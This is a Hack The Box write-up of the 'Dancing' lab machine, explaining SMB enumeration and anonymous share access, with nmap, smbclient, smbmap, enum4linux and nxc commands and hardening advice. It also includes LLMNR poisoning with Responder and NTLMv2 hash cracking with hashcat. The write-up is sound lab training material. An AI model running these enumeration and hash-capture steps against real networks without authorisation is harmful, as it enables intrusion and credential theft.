# Dancing — Hack The Box (Starting Point)

**OS:** Windows  
**Difficulty:** Very Easy  
**IP:** 10.129.12.23  
**Creator:** HTB  
**Release Date:** 2021  

---

## Summary

Dancing is a very easy Windows machine from the HTB Starting Point track that introduces **SMB (Server Message Block) enumeration** — one of the most critical skills for penetration testing in Windows/Active Directory environments. The target exposes an SMB share called `WorkShares` that allows anonymous access (null session — no username, no password). Inside this share, a user's folder contains the flag file. While the machine is simple, it teaches the fundamentals of a protocol that appears on virtually every internal penetration test.

SMB is the backbone of Windows file sharing, printer access, and Active Directory communication. Misconfigured SMB shares are one of the most common findings in enterprise security assessments, regularly leading to data exposure, credential theft, and lateral movement. This machine provides the foundation for understanding these risks.

**Estimated completion time:** 10–15 minutes

---

## Attack Chain

```
Nmap Scan
 ├── Port 135 — MSRPC (Microsoft Remote Procedure Call)
 ├── Port 139 — NetBIOS Session Service
 └── Port 445 — SMB (Server Message Block)
      └── smbclient -L -N → List shares without credentials
           ├── ADMIN$ → Access Denied (admin only)
           ├── C$ → Access Denied (admin only)
           ├── IPC$ → Accessible (limited)
           └── WorkShares → Accessible ANONYMOUSLY
                ├── Amy.J/ → (empty or no flag)
                └── James.P/ → flag.txt → DOWNLOADED
```

---

## Background — The SMB Protocol

### What is SMB?

**SMB (Server Message Block)** is a network file-sharing protocol that allows applications on a network to read and write to files and to request services from server programs. It is the primary protocol for:
- **File sharing** in Windows environments
- **Printer sharing** across the network
- **Inter-process communication (IPC)** via named pipes
- **Active Directory** operations (Group Policy, logon scripts, SYSVOL)

SMB was originally created by IBM in 1983 and later adopted and extended by Microsoft. It is also known as CIFS (Common Internet File System), though CIFS technically refers to an older dialect.

### SMB Protocol Versions

| Version | Introduced | Key Features | Security |
|---------|-----------|-------------|----------|
| **SMBv1** | Windows 2000 | Original protocol | **Vulnerable** — EternalBlue, WannaCry |
| **SMBv2** | Windows Vista/2008 | Performance improvements, reduced chattiness | Improved |
| **SMBv2.1** | Windows 7/2008R2 | Opportunistic locking improvements | Improved |
| **SMBv3.0** | Windows 8/2012 | **Encryption**, multichannel, transparent failover | Strong |
| **SMBv3.0.2** | Windows 8.1/2012R2 | Bug fixes | Strong |
| **SMBv3.1.1** | Windows 10/2016+ | Pre-authentication integrity, AES-128-GCM | **Strongest** |

**Key takeaway:** SMBv1 should ALWAYS be disabled. It is vulnerable to critical exploits like EternalBlue (MS17-010) which powered the WannaCry ransomware attack that affected 200,000+ computers worldwide in 2017.

### SMB Ports

| Port | Protocol | Service | Notes |
|------|----------|---------|-------|
| **139** | TCP | NetBIOS Session Service | Legacy SMB over NetBIOS |
| **445** | TCP | Microsoft-DS | Direct SMB over TCP (modern) |
| **137** | UDP | NetBIOS Name Service | Name resolution |
| **138** | UDP | NetBIOS Datagram Service | Connectionless communication |

Modern Windows systems use **port 445** directly. Port 139 is the legacy path (SMB over NetBIOS over TCP/IP). Both may be open simultaneously.

### SMB Signing

SMB Signing is a security feature that adds a digital signature to each SMB packet, ensuring message integrity and authenticity:

| Setting | Meaning | Security Impact |
|---------|---------|----------------|
| **Signing: False** | Not required | Vulnerable to SMB relay attacks |
| **Signing: True** | Required | Prevents SMB relay attacks |

**SMB relay attacks** exploit unsigned SMB traffic to forward authentication requests to another server, impersonating the victim. When signing is enforced, relay attacks fail because the attacker cannot forge valid signatures.

### SMB Encryption

SMBv3+ supports full transport encryption:
- **SMBv3.0:** AES-128-CCM
- **SMBv3.1.1:** AES-128-GCM (faster, more secure)

Encryption protects the content of SMB traffic from eavesdropping. Without encryption, file contents and credentials may be visible in packet captures.

---

## Enumeration

### Initial Port Scan

```bash
nmap -sC -sV -Pn 10.129.12.23
```

Expected output:
```
PORT    STATE SERVICE       VERSION
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?

Host script results:
|_clock-skew: mean: 3h59m59s, deviation: 0s, median: 3h59m58s
| smb2-time:
|   date: 2021-XX-XXT...
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

| Port | Service | Notes |
|------|---------|-------|
| 135 | MSRPC | Microsoft Remote Procedure Call — used for DCOM, WMI |
| 139 | NetBIOS-SSN | Legacy SMB over NetBIOS |
| 445 | SMB | Microsoft-DS — primary file sharing |

**Key observation from nmap:** "Message signing enabled but **not required**" — this means SMB relay attacks would be possible if there were other targets on the network.

### Understanding the Ports

**Port 135 — MSRPC (Microsoft Remote Procedure Call):**
RPC is used for Windows management operations. It enables:
- WMI (Windows Management Instrumentation) queries
- DCOM (Distributed Component Object Model) operations
- Service management, registry access, and more

Tools like `rpcclient`, `wmiexec`, and `dcomexec` use this port.

**Port 139 — NetBIOS Session Service:**
The legacy pathway for SMB. NetBIOS (Network Basic Input/Output System) provides three services:
- Name Service (137/UDP) — name registration and resolution
- Datagram Service (138/UDP) — connectionless messaging
- Session Service (139/TCP) — connection-oriented file sharing

**Port 445 — Microsoft-DS:**
Direct hosting of SMB over TCP. This is the modern method — no NetBIOS needed. All modern Windows file sharing uses this port.

---

## SMB Share Enumeration

### What Are SMB Shares?

SMB shares are directories on a server that are made accessible over the network. Windows creates several shares by default:

| Share | Type | Description | Access Required |
|-------|------|-------------|----------------|
| **ADMIN$** | Administrative | Maps to `%SYSTEMROOT%` (usually `C:\Windows`) | Local administrator |
| **C$** | Administrative | Maps to `C:\` drive root | Local administrator |
| **D$**, **E$**, etc. | Administrative | Maps to other drive letters | Local administrator |
| **IPC$** | Special | Inter-Process Communication (named pipes) | Varies |
| **PRINT$** | Printer | Printer driver files | Varies |
| **SYSVOL** | Domain | Group Policy objects, login scripts (DCs only) | Domain users |
| **NETLOGON** | Domain | Login scripts (DCs only) | Domain users |
| Custom shares | User-defined | Whatever the admin configured | Configured per-share |

**Administrative shares** (ending in `$`) are hidden by default — they don't appear in Windows Explorer but are accessible by their UNC path (`\\server\C$`).

### Listing Shares with smbclient

```bash
smbclient -L 10.129.12.23 -N
```

**Flags:**
- `-L` — List shares on the target
- `-N` — Null session (no password, no username)

Output:
```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
WorkShares      Disk
```

### Analysis of Each Share

| Share | Access | Description |
|-------|--------|-------------|
| **ADMIN$** | Denied | Administrative share → requires local admin. Access = full system compromise |
| **C$** | Denied | Root of C:\ drive → requires local admin. Can read any file |
| **IPC$** | Allowed | Used for RPC and named pipe communication. Limited but can enumerate users/groups |
| **WorkShares** | **Allowed (anonymous!)** | Custom share with NO authentication required — **MISCONFIGURATION** |

### Alternative SMB Enumeration Tools

| Tool | Command | Strengths |
|------|---------|-----------|
| **smbclient** | `smbclient -L <IP> -N` | Interactive FTP-like interface, built into Kali |
| **smbmap** | `smbmap -H <IP>` | Shows permissions (read/write) for each share automatically |
| **enum4linux** | `enum4linux -a <IP>` | Comprehensive enumeration (shares, users, groups, policies) |
| **enum4linux-ng** | `enum4linux-ng -A <IP>` | Modern Python rewrite of enum4linux with better output |
| **nxc (NetExec)** | `nxc smb <IP> --shares` | Multi-host support, password spraying, modern replacement for CME |
| **rpcclient** | `rpcclient -U '' -N <IP>` | Low-level RPC queries for users, groups, SIDs |

**smbmap example (shows permissions):**
```bash
smbmap -H 10.129.12.23
```
Output:
```
[+] IP: 10.129.12.23:445   Name: 10.129.12.23
    Disk                      Permissions     Comment
    ----                      -----------     -------
    ADMIN$                    NO ACCESS       Remote Admin
    C$                        NO ACCESS       Default share
    IPC$                      READ ONLY       Remote IPC
    WorkShares                READ ONLY
```

**enum4linux comprehensive scan:**
```bash
enum4linux -a 10.129.12.23
```
This attempts to enumerate:
- Workgroup/domain name
- User list (via RID cycling)
- Share list and permissions
- Password policy
- Group membership
- OS information

**nxc (NetExec) enumeration:**
```bash
# Basic info
nxc smb 10.129.12.23

# List shares
nxc smb 10.129.12.23 --shares

# Null session shares
nxc smb 10.129.12.23 --shares -u '' -p ''

# Try guest account
nxc smb 10.129.12.23 --shares -u 'guest' -p ''
```

---

## Exploitation — Anonymous SMB Access

### Why is Anonymous Access Dangerous?

Null session (anonymous) SMB access means anyone on the network — without any credentials — can:
1. **Read files** — potentially containing credentials, source code, or sensitive data
2. **Write files** (if permissions allow) — plant malicious documents, overwrite configs
3. **Enumerate information** — user lists, group membership, password policies
4. **Lateral movement** — use discovered credentials to access other systems

In real-world penetration tests, misconfigured shares are one of the most common findings. They frequently expose:
- Database backups with credentials
- Configuration files with API keys
- Source code with hardcoded passwords
- HR documents, financial data, PII
- Password files, scripts with embedded credentials

### Connect to WorkShares

```bash
smbclient \\\\10.129.12.23\\WorkShares -N
```

**Note on escaping:** In a Linux shell, each `\` must be escaped with another `\`, so `\\server\share` becomes `\\\\server\\share`. Alternatively, use quotes:
```bash
smbclient '//10.129.12.23/WorkShares' -N
```

### Browse and Download

```bash
smb: \> ls
  .                                   D        0  Mon Mar 29 04:22:01 2021
  ..                                  D        0  Mon Mar 29 04:22:01 2021
  Amy.J                               D        0  Mon Mar 29 05:08:24 2021
  James.P                             D        0  Thu Jun  3 04:38:03 2021

smb: \> cd James.P
smb: \James.P\> ls
  .                                   D        0  Thu Jun  3 04:38:03 2021
  ..                                  D        0  Thu Jun  3 04:38:03 2021
  flag.txt                            A       32  Mon Mar 29 05:26:57 2021

smb: \James.P\> get flag.txt
getting file \James.P\flag.txt of size 32 as flag.txt (0.1 KiloBytes/sec)

smb: \James.P\> exit
```

### Read the Flag

```bash
cat flag.txt
```

### Advanced SMB File Operations

```bash
# Download all files recursively
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *

# Upload a file (if write access)
smb: \> put local_file.txt

# Check permissions on current directory
smb: \> ls
# Look for 'A' (archive), 'D' (directory), 'R' (read-only), 'H' (hidden)
```

### Alternative: Mount the Share

For easier file browsing, mount the SMB share locally:

```bash
# Create mount point
mkdir /mnt/workshares

# Mount without credentials
mount -t cifs //10.129.12.23/WorkShares /mnt/workshares -o username=,password=

# Browse like a local filesystem
ls -la /mnt/workshares/
ls -la /mnt/workshares/James.P/
cat /mnt/workshares/James.P/flag.txt

# Unmount when done
umount /mnt/workshares
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| flag.txt | `\\10.129.12.23\WorkShares\James.P\flag.txt` | Anonymous SMB access → browse to James.P → download |

---

## SMB Commands Reference

### smbclient Commands

| Command | Description |
|---------|-------------|
| `ls` | List files in current directory |
| `cd <dir>` | Change directory |
| `pwd` | Print current directory |
| `get <file>` | Download a file |
| `put <file>` | Upload a file |
| `mget *` | Download multiple files |
| `mput *` | Upload multiple files |
| `mkdir <dir>` | Create a directory |
| `rm <file>` | Delete a file |
| `rmdir <dir>` | Delete a directory |
| `recurse ON` | Enable recursive operations |
| `prompt OFF` | Disable confirmation prompts |
| `allinfo <file>` | Show file metadata |
| `exit` / `quit` | Disconnect |

### Share Permission Types

| Permission | Abbreviation | Access Level |
|-----------|-------------|-------------|
| **Read** | `READ ONLY` | List and download files |
| **Write** | `READ, WRITE` | List, download, upload, modify files |
| **Full** | `READ, WRITE` + admin | All operations including permission changes |
| **No Access** | `NO ACCESS` | Cannot connect to the share |

---

## Real-World SMB Attacks

### Historical SMB Exploits

| Attack | CVE / Tool | Description |
|--------|-----------|-------------|
| **EternalBlue** | MS17-010 / CVE-2017-0144 | SMBv1 RCE — powered WannaCry ransomware (200K+ machines affected globally) |
| **EternalRomance** | MS17-010 | Another SMBv1 exploit from the Shadow Brokers NSA leak |
| **SMBGhost** | CVE-2020-0796 | SMBv3.1.1 compression RCE — wormable, pre-auth |
| **PrintNightmare** | CVE-2021-34527 | Print spooler RCE via SMB — widely exploited |
| **SMB Relay** | ntlmrelayx | Forward NTLM authentication to another host, impersonate victim |
| **LLMNR/NBT-NS Poisoning** | Responder | Capture NTLMv2 hashes via name resolution poisoning |

### SMB Relay Attacks (Advanced)

SMB relay attacks work when SMB signing is **not required**:

```
Victim → (authentication) → Attacker → (relayed auth) → Target Server
```

The attacker intercepts an authentication request and forwards it to another server, gaining access as the victim. Tools:
- **Responder** — captures hashes via LLMNR/NBT-NS/MDNS poisoning
- **ntlmrelayx** (Impacket) — relays captured authentication
- **MultiRelay** — multi-target relay

**Mitigation:** Enforce SMB signing on all systems (`RequireSecuritySignature = True`).

### LLMNR Poisoning

LLMNR (Link-Local Multicast Name Resolution) is a fallback name resolution protocol. When DNS fails, Windows broadcasts an LLMNR query. An attacker on the same network can respond, claiming to be the requested server:

```bash
# Attacker runs Responder
responder -I eth0

# When a victim's name resolution fails, Responder answers
# and captures the NTLMv2 hash

# Crack with hashcat
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
```

---

## Defense Recommendations

### SMB Hardening Checklist

1. **Disable SMBv1** — On all systems. It is vulnerable to EternalBlue and other critical exploits
   ```powershell
   # PowerShell (Windows)
   Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol
   Set-SmbServerConfiguration -EnableSMB1Protocol $false
   ```

2. **Enforce SMB Signing** — Prevents relay attacks
   ```
   # Group Policy
   Computer Configuration → Policies → Windows Settings → Security Settings 
   → Local Policies → Security Options
   → "Microsoft network server: Digitally sign communications (always)" = Enabled
   ```

3. **Enable SMB Encryption** — Protects data in transit (SMBv3+)
   ```powershell
   Set-SmbServerConfiguration -EncryptData $true
   ```

4. **Disable Null Sessions** — Prevent anonymous access
   ```
   # Group Policy
   → "Network access: Restrict anonymous access to Named Pipes and Shares" = Enabled
   → "Network access: Do not allow anonymous enumeration of SAM accounts" = Enabled
   → "Network access: Do not allow anonymous enumeration of SAM accounts and shares" = Enabled
   ```

5. **Review Share Permissions** — Audit all shares for unnecessary access
   ```powershell
   Get-SmbShare | Get-SmbShareAccess
   ```

6. **Remove Unnecessary Shares** — Delete custom shares that are no longer needed

7. **Network Segmentation** — Limit SMB access to only the systems and users that need it. Block port 445 at network boundaries

8. **Monitor SMB Activity** — Enable Windows Event Logging for SMB access:
   - Event ID 5140 — Network share was accessed
   - Event ID 5145 — Network share object check
   - Event ID 4625 — Failed logon (for brute force detection)

---

## Key Takeaways

1. **SMB is Everywhere** — Port 445 is one of the most common open ports on Windows machines and in Active Directory environments. SMB enumeration should be one of the first steps in any internal penetration test. It reveals shares, users, groups, password policies, and sometimes credentials

2. **Anonymous/Null Session Access** — Misconfigured SMB shares that allow null-session access are a frequent finding. Always try `-N` (smbclient), `-u '' -p ''` (nxc), or empty credentials with every SMB enumeration tool. Even partial anonymous access to IPC$ can reveal user lists via RID cycling

3. **Administrative Shares** — `ADMIN$`, `C$`, and `IPC$` are created by default on Windows. Access to `ADMIN$` or `C$` indicates local administrator privileges — this is equivalent to having a shell on the machine. Tools like psexec use `ADMIN$` for remote code execution

4. **Know Multiple Tools** — Use smbclient for interactive browsing, smbmap for permission mapping, enum4linux for comprehensive enumeration, and nxc for multi-host assessments. Each tool has strengths; a thorough assessment uses several

5. **SMB Signing Matters** — When nmap shows "signing enabled but not required," SMB relay attacks are possible. This is a common finding that enables significant lateral movement. Always note signing status in your assessment report

6. **Defense in Depth** — This machine's misconfiguration (anonymous share access) is simple, but in real environments the same flaw can expose databases, source code, credentials, and sensitive business documents. Enterprises should disable null sessions, enforce signing, enable encryption, and audit share permissions regularly

7. **OSCP Relevance** — SMB enumeration is fundamental to OSCP. Nearly every Windows machine involves SMB in some way — share enumeration, credential discovery, or lateral movement. The methodology here (nmap → list shares → check anonymous access → browse) is used on every OSCP Windows machine

---

## References

- SMB Protocol Documentation: https://docs.microsoft.com/en-us/windows/win32/fileio/microsoft-smb-protocol-and-cifs-protocol-overview
- smbclient Manual: `man smbclient`
- HackTricks — SMB Enumeration: https://book.hacktricks.xyz/network-services-pentesting/pentesting-smb
- MS17-010 (EternalBlue): https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010
- Microsoft SMB Signing Documentation: https://docs.microsoft.com/en-us/troubleshoot/windows-server/networking/overview-server-message-block-signing
- CIS Benchmark — Windows Server SMB Hardening: https://www.cisecurity.org/benchmark/microsoft_windows_server
- MITRE ATT&CK — T1021.002 Remote Services: SMB/Windows Admin Shares: https://attack.mitre.org/techniques/T1021/002/
